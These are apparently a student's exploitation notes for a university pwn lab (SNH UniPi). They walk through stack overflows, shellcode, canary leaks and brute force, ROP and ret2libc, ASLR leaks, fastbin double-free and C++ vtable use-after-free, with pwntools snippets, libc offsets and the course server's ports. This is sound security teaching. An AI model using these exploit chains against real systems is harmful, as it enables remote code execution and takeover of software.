# 🐛 Binary Exploitation — Friendly Notes

A gentle, step-by-step companion to the SNH (UniPi) pwn challenges.
Pair it with [`CHEATSHEET.md`](./CHEATSHEET.md) when you just need the one-liner.

> **How to read this:** each section is *"here's the idea → here's the commands → here's the code"*.
> Skim the tables, copy the snippets, ignore the rest until you need it.

---

## 📑 Table of Contents

1. [The 30-second mental model](#1-the-30-second-mental-model)
2. [Toolbox & commands you'll keep using](#2-toolbox--commands-youll-keep-using)
3. [Step 0 — Recon a binary](#3-step-0--recon-a-binary)
4. [Finding the offset to RIP](#4-finding-the-offset-to-rip)
5. [Technique 1 — Overwrite a variable / return address](#5-technique-1--overwrite-a-variable--return-address)
6. [Technique 2 — Shellcode injection (NX off)](#6-technique-2--shellcode-injection-nx-off)
7. [Technique 3 — Beating the stack canary](#7-technique-3--beating-the-stack-canary)
8. [Technique 4 — ret2func & ret2libc (NX on)](#8-technique-4--ret2func--ret2libc-nx-on)
9. [Technique 5 — ROP (gadgets)](#9-technique-5--rop-gadgets)
10. [Technique 6 — Leaking addresses (defeat ASLR/PIE)](#10-technique-6--leaking-addresses-defeat-aslrpie)
11. [Technique 7 — The heap: fastbin double-free](#11-technique-7--the-heap-fastbin-double-free)
12. [Technique 8 — Heap targets when GOT is locked](#12-technique-8--heap-targets-when-got-is-locked)
13. [Technique 9 — C++ use-after-free (vtables)](#13-technique-9--c-use-after-free-vtables)
14. [Important offsets & numbers](#14-important-offsets--numbers)
15. [Challenge-by-challenge index](#15-challenge-by-challenge-index)
16. [Troubleshooting ("it crashed")](#16-troubleshooting-it-crashed)

---

## 1. The 30-second mental model

Every exploit is the same three questions:

| Question | What you're doing |
|---|---|
| **① Where's the bug?** | Some input writes further than it should (overflow, double-free, use-after-free). |
| **② What can I control?** | A return address? A function pointer? A GOT entry? A heap chunk? |
| **③ Where do I point it?** | Your shellcode, a win-function, `system("/bin/sh")`, or a one-gadget. |

Mitigations just remove one of these. Your job is to find a way around whichever one is in your way.

```
 bug  ──▶  control the instruction pointer  ──▶  point it somewhere useful  ──▶  shell 🎉
```

---

## 2. Toolbox & commands you'll keep using

| Tool | What it's for | Typical command |
|---|---|---|
| **pwntools** | write the exploit in Python | `from pwn import *` |
| **checksec** | see which protections are on | `checksec ./chal` or `pwn checksec ./chal` |
| **ROPgadget** | find ROP gadgets | `ROPgadget --binary ./chal \| grep 'pop rdi'` |
| **ropper** | find gadgets (alt) | `ropper -f ./chal --search 'pop rsi'` |
| **one_gadget** | find instant-shell addresses in libc | `one_gadget ./libc.so.6` |
| **nm / readelf** | find symbol offsets in libc | `nm -D ./libc.so.6 \| grep system` |
| **gdb + pwndbg** | debug, inspect heap/stack | `gdb ./chal` |

**pwndbg mini-commands (inside gdb):**

| Command | Shows |
|---|---|
| `vmmap` | memory map + load addresses (libc base!) |
| `info proc mappings` | same, raw |
| `got` / `got system` | GOT entries and their current values |
| `plt` | PLT stubs |
| `fastbins` | current fastbin lists (heap) |
| `vis` | pretty heap chunk visualization |
| `search -t string "flag.txt"` | find a string in memory |
| `cyclic 200` / `cyclic -l 0x...` | make/solve a De Bruijn pattern |

**Boilerplate exploit header:**

```python
from pwn import *
context.binary = ELF("./chal", checksec=False)   # auto-sets arch/os
context.log_level = "error"                       # quiet; use "debug" to see bytes
p = remote("lettieri.iet.unipi.it", PORT)        # or: p = process("./chal")
# ... build payload ...
p.sendline(payload)
p.interactive()
```

> 💡 **Forking server note:** every challenge forks a child per connection. That means the
> canary, ASLR layout and secret keys are **the same for every connection**. So you can leak
> a secret on connection #1 and reuse it on connection #2, and brute-forcing a canary works.

---

## 3. Step 0 — Recon a binary

Run this first, every time:

```bash
checksec ./chal          # what am I up against?
file ./chal              # 64-bit? stripped?
ROPgadget --binary ./chal | grep -E 'pop rdi|pop rsi|ret'
```

Read the `checksec` output like this:

| Line | "Enabled" means | "Disabled" means → your move |
|---|---|---|
| **NX** | stack/heap not executable → no shellcode | disabled → **inject shellcode** |
| **PIE** | binary at random address → need leak | disabled → gadgets/GOT/PLT at **fixed** addresses |
| **Canary** | overflow of RIP is detected | — → straight overflow |
| **RELRO** | `Full` = GOT read-only | `Partial`/none → **overwrite GOT** |

---

## 4. Finding the offset to RIP

The distance from your buffer to the saved return address.

```python
# 1) send a unique pattern
p.sendline(cyclic(200, n=8))          # n=8 for 64-bit
# 2) let it crash, read RSP/RIP in gdb, then:
cyclic_find(0x6161616161616166, n=8)  # → the offset
```

Common offsets in this challenge set: **40, 56, 72, 88, 136, 504** (see §15).

---

## 5. Technique 1 — Overwrite a variable / return address

**When:** simple overflow, no protections. The warm-up (`stack1`–`stack4a`).

**Idea:** write past the buffer until you reach either a magic variable or the saved RIP, then put the value you want there.

```python
offset = 64
payload  = b"A" * offset
payload += p32(0x496c5962)        # stack1: overwrite an int with a magic value
# or, to redirect execution:
payload += p64(elf.symbols.printflag)   # stack3/4: jump to a win-function
```

**Input can arrive in different ways** — same idea, different delivery:

| Challenge | Input comes from |
|---|---|
| stack1 | `argv[1]` → `process([path, payload])` |
| stack2 | environment variable → `process(path, env={"ExploitEducation": payload})` |
| stack3/4 | stdin → `p.sendline(payload)` |

---

## 6. Technique 2 — Shellcode injection (NX off)

**When:** NX is **disabled** (executable stack or heap). Challenges `stack4.5`, `stack5`, `stack5a`, `myheap0`.

**Idea:** put your own machine code in memory, overwrite RIP to jump to it.

```python
context.arch = "amd64"
shellcode = asm(shellcraft.sh())                 # ~48 bytes, spawns /bin/sh, no null/newline
# for setgid binaries, drop privileges first:
shellcode = asm(shellcraft.setregid()) + asm(shellcraft.sh())
```

**Three things that bite you:**

| Problem | Fix |
|---|---|
| Shellcode uses ~48 bytes of stack *below itself* while running | leave **≥ 48 bytes** of scratch after it, or it overwrites itself |
| `gets()` stops at newline (`0x0a`) | shellcraft output is already newline-free ✅ |
| You don't know the exact jump address | **NOP-sled** + aim into the middle, or **brute-force** |

**NOP-sled pattern** (land anywhere in the sled → slides into shellcode):

```python
payload  = asm('nop') * nopsled_len
payload += shellcode
payload += b"A" * 48            # scratch space
payload += p64(target_guess)
```

**Brute-forcing the stack address** (ASLR off, forking server = stable map):

```python
# stack5a: walk the [stack] mapping 16 bytes at a time
for base in range(0x7ffffffff000, 0x7ffffffde000, -16):
    target = base - total_size
    p = remote(host, 4405)
    p.sendline(payload + p64(target))
    p.sendline(b"echo PWNED1337")
    if b"PWNED1337" in p.recvline(timeout=0.3):
        p.interactive(); break
    p.close()
```

---

## 7. Technique 3 — Beating the stack canary

**When:** `Canary` is enabled. A secret value sits between the locals and the saved RIP; if you overflow over it, the program aborts with `*** stack smashing detected ***`.

**Rule:** you must put the **exact** canary back in your payload so the check passes.

```python
payload  = b"A" * offset
payload += p64(canary)   # the real canary — unchanged
payload += b"A" * 8      # saved RBP (junk is fine)
payload += p64(target)   # saved RIP
```

Two ways to get the canary:

### 7a. Leak it (format string) — `canary0`
If the program does `printf(buf)` with your input, `%N$p` prints the N-th stack slot:

```python
p.sendline(b"%69$p")
canary = int(p.recvline().split(b"0x")[1], 16)   # 69th slot happened to be the canary
```

### 7b. Brute-force it byte-by-byte — `canary2`
No leak? The canary's lowest byte is always `\x00`. Fix known bytes, try 0–255 for the next one;
the **correct** byte is the one that does *not* trigger "stack smashing". Forking server ⇒ canary is constant.

```python
canary = b"\x00"
for pos in range(1, 8):                 # 7 unknown bytes
    for guess in range(256):
        r = send(b"A"*504 + canary + bytes([guess]))
        if b"stack smashing" not in r:
            canary += bytes([guess]); break
```
> 256 × 7 ≈ 1792 tries max — totally doable.

---

## 8. Technique 4 — ret2func & ret2libc (NX on)

**When:** NX on, so you can't run your own bytes — you **reuse** code that's already there.

- **ret2func:** jump to a helpful function already in the binary (e.g. `printflag`). Just overwrite RIP with its address.
- **ret2libc:** the binary has no win-function, but libc has `system()` and the string `/bin/sh`. Build a tiny chain:

```python
# conceptually: system("/bin/sh")
payload  = b"A"*offset
payload += p64(ret)        # stack alignment (see §16)
payload += p64(pop_rdi)    # rdi = first argument
payload += p64(binsh_addr) # address of "/bin/sh" in libc
payload += p64(system_addr)
```

In the ASLR challenges this is done by `aslr_common.mkrop(pad, libc_base)` — a ready-made
`execve("/bin/sh", 0, 0)` chain that you just rebase onto the libc base you leaked.

---

## 9. Technique 5 — ROP (gadgets)

**When:** you need to do several things (set registers, write memory, call a function) using only
pieces of existing code. A **gadget** is a few instructions ending in `ret`.

**The two gadgets you'll want 90% of the time:**

| Gadget | Sets | How it's used |
|---|---|---|
| `pop rdi ; ret` | 1st argument | `p64(pop_rdi) + p64(value)` |
| `pop rsi ; pop r15 ; ret` | 2nd argument | `p64(pop_rsi_r15) + p64(value) + p64(junk)` |

> ⚠️ There's rarely a clean `pop rsi ; ret` — it's usually `pop rsi ; pop r15 ; ret`, so **always add a junk qword** for r15.

### Writing a string into memory with ROP
No `"flag.txt"` string in the binary? Write it yourself using a `mov [rsi], rdi ; ret` gadget:

```python
payload += p64(pop_rsi_r15) + p64(dst) + b"B"*8   # rsi = destination
payload += p64(pop_rdi)     + b"flag.txt"         # rdi = 8 bytes to write
payload += p64(mov_rsi_rdi)                        # *dst = "flag.txt"
# repeat with dst+8 and b"\x00"*8 to null-terminate
```

**Finding a writable scratch address:** `readelf -Wl ./chal` → pick a `RW` `LOAD` segment. Pages are
`0x1000`-aligned, so unused space before a section (e.g. `0x403230 - 0x230`) is writable.

### Worked example — `rop3`: `execlp("cat","cat","flag.txt",NULL)`
Used because the remote has no usable `/bin/sh`, and `execlp` searches `$PATH` so you don't need an absolute path.

| Register | Value | Gadget |
|---|---|---|
| rdi | `"cat"` ptr | `pop rdi ; ret` |
| rsi | `"cat"` ptr (argv0) | `pop rsi ; pop r15 ; ret` |
| rdx | `"flag.txt"` ptr (argv1) | `pop rdx ; ret` |
| rcx | `NULL` (argv end) | `pop rcx ; pop rbx ; ret` |

---

## 10. Technique 6 — Leaking addresses (defeat ASLR/PIE)

> This is the big one. With ASLR/PIE on, you don't know where anything is. You first **leak**
> one real runtime address, then compute the base:
>
> ```
> base = leaked_address − known_offset_of_that_symbol
> ```
>
> From the base you can locate every gadget/function in that module.

Here are **all six leak tricks** used across the challenges:

| # | Trick | When it works | Used in |
|---|---|---|---|
| **A** | Call `write`/`puts` on a **GOT entry** to print a resolved libc pointer | no-PIE binary (fixed GOT) | `aslr0` |
| **B** | **Morph** a GOT entry with an `add [r15], rdi` gadget, then leak it | limited gadgets, no clean write | `aslr1` |
| **C** | Read a **leftover saved return address** off the stack → PIE base | a function echoes a fixed-size buffer | `aslr2` |
| **D** | Heap **read** primitive (fastbin dup) + the program's `search`/print | heap bug + a print command | `myheap2` |
| **E** | Read a **C++ vtable pointer** (points into the binary) → PIE base | C++ use-after-free | `objects2` |
| **F** | **Format string** `%N$p` to read a stack slot | `printf(user_input)` | `canary0` |

### Trick A — leak a GOT entry (no-PIE)
GOT slots of already-called functions hold `libc_base + offset`. Print one, subtract the offset:

```python
# aslr0: write(1, listen@got, 8)
payload  = b"A"*offset
payload += p64(pop_rsi_r15) + p64(listen_got) + b"B"*8
payload += p64(write_wrapper)          # fd=1 already set by that function
leak = u64(p.recvn(8))
libc_base = leak - 0xfefa0             # 0xfefa0 = offset of listen() in this libc
```

### Trick B — morph a GOT entry (clever, when you lack a write+call)
You have an *already resolved* `fork@got` and an `add qword [r15], rdi ; ret` gadget. Add
`(write_off − fork_off)` to turn `fork@got` into a pointer to `write`, then call `fork@plt`:

```python
# rdi = delta, r15 = fork_got, then add; now fork@plt actually calls write()
pop_rdi; (write_off - fork_off)
pop_rsi_r15; fork_got; fork_got
add_r15_rdi                      # *fork_got += delta
pop_rdi; 1
fork_plt                         # == write(1, fork_got, ...) → leak
libc_base = leak - write_off
```

### Trick C — leak PIE base from the stack
A function writes out a fixed-size buffer that still contains a return address into the binary:

```python
# aslr2: bytes [56:64] of the echoed buffer = a return address inside the PIE
memcpy_return = u64(leak[56:64])
pie_base = memcpy_return - 0x12e9        # 0x12e9 = that instruction's offset in the binary
```

### Trick D — heap read → libc leak
Use a double-free (next section) to make a key's data pointer overlap a GOT entry, then `search` it:

```python
# myheap2: point a key at accept@got-16, then 's'earch it
accept_got = 0x4032b8 - 16
leak = u64(p.recvn(8))
libc_base = leak - 0xfeda0                # accept() offset
```

### Trick E — leak PIE from a C++ vtable pointer
A C++ object starts with a vtable pointer that lives in the binary. Free the object, reallocate
its memory as a readable buffer, read the pointer:

```python
# objects2
vptr = u64(leak)
pie_base = vptr - (0x7c78 + 16)   # _ZTV8Derived1 symbol; +16 skips the RTTI header
```
> 📌 The `_ZTVnClassName` symbol points **16 bytes before** the real function table. Always `+16`.

### Trick F — format string leak
```python
p.sendline(b"%69$p")                                  # read 69th stack qword
val = int(p.recvline().split(b"0x")[1], 16)
```

> 🌐 **Remote `+0x2000` quirk:** on this server the `[vvar_vclock]` page that exists locally is
> missing, so libc is loaded `0x2000` higher. Scripts add `+ 0x2000` to **absolute libc addresses**
> when going remote. Offsets *inside* libc don't change.

---

## 11. Technique 7 — The heap: fastbin double-free

**When:** you can `free()` the same small chunk twice (or trick the allocator into it).

**The picture:** freeing a small chunk pushes it onto a "fastbin" (a singly-linked stack). Freeing it
**twice** makes the list loop back on itself. That lets you hand the allocator a fake `fd` pointer and
eventually get `malloc()` to return **any address you want**.

**The recipe (memorize this rhythm):**

| Step | Action | Result |
|---|---|---|
| 1 | allocate chunk `A` | — |
| 2 | `free(A)` then `free(A)` | fastbin loops on `A` (double-free) |
| 3 | `malloc` → get `A`, write `target-16` into it | overwrites `A`'s `fd` |
| 4 | `malloc` → get `A` again | `target-16` copied to fastbin head |
| 5 | `malloc` → **returns `target`** | now you own that memory 🎉 |

```python
# myheap1 essence (Partial RELRO → overwrite free@got with system)
p.send(b"a1" + b"A"*8)         # alloc key '1'
p.send(b"d1"); p.send(b"d1")   # double free
p.send(b"a2" + p64(free_got-16))   # step3: set fd → target
p.send(b"a3" + b"/bin/sh\x00")     # a chunk holding our command
p.send(b"a4" + p64(system_plt))    # step5: write system into free@got
p.send(b"d3")                      # free("/bin/sh") → system("/bin/sh")
```

### If a double-free *check* blocks you (`myheap1b`)
Modern `free()` aborts if the chunk is **already** the fastbin head. Bypass by freeing a second
chunk in between so `A` isn't the head when you free it again:

```python
free(A); free(B); free(A)      # ✅ allowed — A wasn't the head the 2nd time
```

---

## 12. Technique 8 — Heap targets when GOT is locked

Once you have "write anywhere" from the heap, **where** do you point it? Depends on RELRO:

| Protection | GOT writable? | Best target | Why |
|---|---|---|---|
| Partial RELRO | ✅ yes | `free@got` → `system` | simplest; free a `/bin/sh` chunk to trigger |
| Full RELRO | ❌ no | `__free_hook` → `system` | it's a plain libc pointer, not protected |
| Full RELRO, no hooks | ❌ no | `__exit_funcs`/`_dl_fini` → **one-gadget** | runs on exit; you can't set args, so use a one-gadget |
| Full RELRO + Pointer Guard | ❌ | `__free_hook` (still works!) | Pointer Guard only protects *mangled* `atexit`-style pointers |

**Mapping to challenges:**

| Challenge | Protection added | Target |
|---|---|---|
| `myheap1` | Partial RELRO | `free@got` → `system@plt` |
| `myheap1b` | + double-free check | same (use the `free(A);free(B);free(A)` bypass) |
| `myheap1c` | + Full RELRO | `_dl_fini` entry → one-gadget (`execve`) |
| `myheap1d` | + Pointer Guard | `__free_hook` → `system` |
| `myheap2` | Full RELRO + ASLR | leak first (Trick D) → then `free@got` → `system` |

**One-gadget:** a single libc address that spawns a shell by itself. Find them with
`one_gadget ./libc.so.6` — but each has **constraints** (like `rsi == NULL` or `r12 == NULL`) that
must hold at the moment you jump. Pick one whose constraints your register state already satisfies.

```python
# myheap1d concrete (remote, note the +0x2000)
free_hook = 0x7ffff7fc70a8 - 16 + 0x2000
system    = 0x7ffff7e44e50      + 0x2000
```

---

## 13. Technique 9 — C++ use-after-free (vtables)

**When:** a C++ object with virtual methods is freed but still used (`objects1`, `objects2`).

**The picture:** a C++ object's first 8 bytes are a **vtable pointer** → a table of function
pointers. Calling a virtual method does `call [vtable + slot]`. If you can realloc the freed
object's memory and overwrite that vtable pointer, you redirect the next virtual call.

```
object A (freed) ──realloc as buffer B──▶  B[0..8] = &C   (fake vtable pointer)
                                           C[0..8] = one_gadget
useobj(A)  →  call (*A.vptr)()  →  one_gadget  →  shell
```

```python
# objects1 essence
p.send(b"oA116")                 # create object A (Derived1)
p.send(b"DA")                    # delete it (now dangling)
p.send(b"cB16"); ...             # reallocate its memory as key B
p.send(b"cC08"); ...             # key C will be our fake vtable
p.send(b"aB" + p64(addr_C))      # B[0] = &C  → overwrite vptr
p.send(b"aC" + p64(one_gadget))  # C[0] = one-gadget
p.send(b"uA")                    # use object → calls one-gadget
```

`objects2` is the final boss: **all** mitigations + PIE + ASLR. You chain the leaks:
1. **Trick E** (vtable read) → PIE base.
2. fastbin-dup a key over `listen@got`, `search` it → libc base.
3. UAF vtable overwrite → one-gadget → shell.
(Three separate connections; secrets stay the same across forks.)

---

## 14. Important offsets & numbers

### Buffer → RIP offsets (this challenge set)

| Offset | Challenges |
|---|---|
| 40 | aslr1, rop1, rop2 |
| 56 | aslr0, aslr2 |
| 64 | stack1, stack2, stack3 |
| 72 | stack4a |
| 88 | stack4 |
| 136 | stack4.5, stack5, stack5a, rop3 |
| 504 | canary0, canary2 |

### libc symbol offsets (the provided `libc.so.6`)

| Symbol | Offset | | Symbol | Offset |
|---|---|---|---|---|
| `system` | `0x48e50` | | `pop rdx ; ret` | `0xcb1cd` |
| `listen` | `0xfefa0` | | `pop rsi ; ret` | `0x2890f` |
| `accept` | `0xfeda0` | | `pop rcx ; pop rbx ; ret` | `0xe4e1a` |
| `write` | `0xeef20` | | `mov [rsi], rdi ; ret` | `0x118aad` |
| `fork` | `0xcb470` | | one-gadget (execve) | `0xcbd20` |
| `execlp` | `0xcbb20` | | | |

> Verify with your own libc: `nm -D ./libc.so.6 | grep system` and
> `ROPgadget --binary ./libc.so.6 | grep 'pop rdx'`. Then **remote = local + 0x2000** for absolutes.

### Heap header facts (64-bit)

| Thing | Value |
|---|---|
| chunk header (size + prev_size) | 16 bytes |
| `fd` offset from chunk | 16 (`0x10`) |
| `bk` offset from chunk | 24 (`0x18`) |
| `PREV_INUSE` flag | lowest bit of size field |
| "point a key at X" for a fastbin | use `X - 16` (header offset) |

---

## 15. Challenge-by-challenge index

| Challenge | Port | Bug | Key technique | Notes |
|---|---|---|---|---|
| stack1 | — | overflow (argv) | overwrite int var | magic `0x496c5962` |
| stack2 | — | overflow (env) | overwrite int var | input via env |
| stack3 | — | overflow | ret2func `printflag` | — |
| stack4 / 4a | — | overflow | ret2func | offsets 88 / 72 |
| stack4.5 | — | `gets` + RWX buf | shellcode → `gbuf` | NX off |
| stack5 | — | `gets` | shellcode on stack | addr from gdb |
| stack5a | 4405 | `gets` (networked) | NOP-sled + **brute-force** addr | NX off, ASLR off |
| canary0 | 4410 | `printf(buf)` + `gets` | **leak canary** (fmt str) → ret | — |
| canary2 | 4412 | `fread` len-controlled | **brute-force canary** | 504 offset |
| aslr0 | 4440 | overflow | **Trick A** leak → ret2libc | no-PIE |
| aslr1 | 4441 | overflow | **Trick B** leak (add gadget) | needs `add [r15],rdi` |
| aslr2 | 4442 | overflow | **Trick C** → **A** → ret2libc | 3 stages, PIE |
| rop1 | 4491 | `gets` | ROP `catfile("flag.txt")` | string in binary |
| rop2 | 4492 | `gets` | ROP write string → `catfile` | `mov [rsi],rdi` |
| rop3 | 4493 | `gets` | ROP `execlp("cat",...)` | no shell remotely |
| myheap0 | 4460 | off-by-one | `unlink()` + shellcode | RWX heap, ASLR off |
| myheap1 | 4461 | double-free | fastbin dup → `free@got`=`system` | Partial RELRO |
| myheap1b | 4467 | double-free (checked) | dup bypass `A,B,A` | + DF check |
| myheap1c | 4468 | double-free | `_dl_fini` → one-gadget | Full RELRO |
| myheap1d | 4466 | double-free | `__free_hook` → `system` | + Pointer Guard |
| myheap2 | 4462 | double-free + search | **Trick D** leak → dup → shell | Full RELRO + ASLR |
| objects1 | 4463 | C++ UAF | vtable overwrite → one-gadget | — |
| objects2 | 4464 | C++ UAF | **Trick E** + leak + UAF | all mitigations |

---

## 16. Troubleshooting ("it crashed")

| Symptom | Likely cause | Fix |
|---|---|---|
| Segfault **inside libc**, in a `movaps` | stack not 16-byte aligned | add one extra `ret` gadget before the libc call |
| `*** stack smashing detected ***` | canary wrong/missing | leak or brute-force it, place it exactly (§7) |
| Leak looks like `0x7fxxxxxxxxxx` but base math is wrong | used local offset on remote | remember **remote libc = local + 0x2000** |
| `pop rsi` gadget "eats" my next value | it's `pop rsi ; pop r15 ; ret` | add a junk qword for r15 |
| Heap commands interfere with each other | sends arrive merged | add `sleep(0.2)` between `p.send()`s |
| one-gadget doesn't pop a shell | its constraint isn't met | try another one-gadget (`r12/rsi/rdx == NULL`) |
| Shellcode runs then crashes | it overwrote itself | leave ≥48 bytes scratch after it |
| `malloc` returns wrong address | miscounted the `-16` header | "point at X" means write `X - 16` as the fake fd |
```
